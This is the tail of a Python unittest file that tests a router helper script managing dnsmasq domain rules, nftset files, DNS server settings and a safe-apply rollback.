        self.assertIn('domain_rules_disabled=1\n', self.run_helper('health').stdout)

        # Safe Apply confirm/rollback path also stashes immediately on safe-rollback.
        self.run_helper('probe')  # cache 0
        self.run_helper('safe-arm', '90', 'dhcp', stdin='dnsmasq-full\n')
        self.run_helper('dnsmasq-install', 'download')
        self.run_helper('dnsmasq-install', 'swap')
        self.run_helper('dnsmasq-install', 'verify')
        self.assertTrue((dnsmasq_dir / 'user-direct.conf').is_file())
        self.assertTrue((dnsmasq_dir / 'pilot-name-svc.conf').is_file())
        (self.root / 'dnsmasq-restarted').unlink(missing_ok=True)
        self.run_helper('safe-rollback')
        self.assertFalse((dnsmasq_dir / 'user-direct.conf').exists())
        self.assertFalse((dnsmasq_dir / 'pilot-name-svc.conf').exists())
        self.assertTrue((self.router / 'disabled-dnsmasq' / 'user-direct.conf').is_file())
        self.assertTrue((self.root / 'dnsmasq-restarted').exists())
        self.assertIn('domain_rules_disabled=1\n', self.run_helper('health').stdout)

    def test_no_new_nftset_files_written_when_dnsmasq_lacks_nftset(self):
        self._install_nftset_aware_dnsmasq_init()
        dnsmasq_dir = self.root / 'dnsmasq.d'
        disabled_dir = self.router / 'disabled-dnsmasq'
        disabled_dir.mkdir(parents=True, exist_ok=True)
        (disabled_dir / 'user-direct.conf').write_text('server=/old.example/77.88.8.8\nnftset=/old.example/inet#fw4#direct4\n')
        (disabled_dir / 'pilot-name-svc.conf').write_text('server=/svc.example/1.1.1.1\nnftset=/svc.example/inet#fw4#vpn4\n')
        (self.router / 'domain-rules-disabled').write_text('')
        name_dir = self.router / 'name-files'
        name_dir.mkdir(parents=True, exist_ok=True)
        (name_dir / 'svc').write_text('svc.example\n')
        (name_dir / 'svc.meta').write_text('target=vpn\n')

        self.env['DNSMASQ_NO_NFTSET'] = '1'
        self.run_helper('name-put', 'newsvc', 'vpn', stdin='new.example\n#pilot-end 1\n', ok=False)
        self.assertFalse((dnsmasq_dir / 'pilot-name-newsvc.conf').exists())
        self.assertFalse((disabled_dir / 'pilot-name-newsvc.conf').exists())
        self.assertFalse((name_dir / 'newsvc').exists())

        self.run_helper('set-domains', stdin='direct=newblocked.example\n', ok=False)
        self.assertFalse((dnsmasq_dir / 'user-direct.conf').exists())
        self.assertNotIn('newblocked.example', (disabled_dir / 'user-direct.conf').read_text())

        # set-dns must not emit pilot-name-*.conf into dnsmasq.d when nftset is unsupported.
        self.run_helper('set-dns', stdin='ru=77.88.8.8\nglobal=9.9.9.9\n')
        self.assertFalse((dnsmasq_dir / 'pilot-name-svc.conf').exists())
        self.assertIn('/9.9.9.9', (disabled_dir / 'pilot-name-svc.conf').read_text())

        # safe-rollback of rules must not restore nftset files into dnsmasq.d when nftset is unsupported.
        (self.router / 'safe-sim').mkdir(exist_ok=True)
        self.run_helper('safe-arm', '90', 'rules', stdin='rules\n')
        self.run_helper('safe-rollback')
        self.assertFalse((dnsmasq_dir / 'user-direct.conf').exists())
        self.assertFalse((dnsmasq_dir / 'pilot-name-svc.conf').exists())
if __name__=='__main__':
    parser=argparse.ArgumentParser(); parser.add_argument('--work-dir',required=True); parser.add_argument('--source-root')
    args,remaining=parser.parse_known_args(); WORK=args.work_dir
    if WORK: os.makedirs(WORK, exist_ok=True)
    if args.source_root: ROOT=Path(args.source_root)
    unittest.main(argv=[__file__,*remaining],verbosity=2)
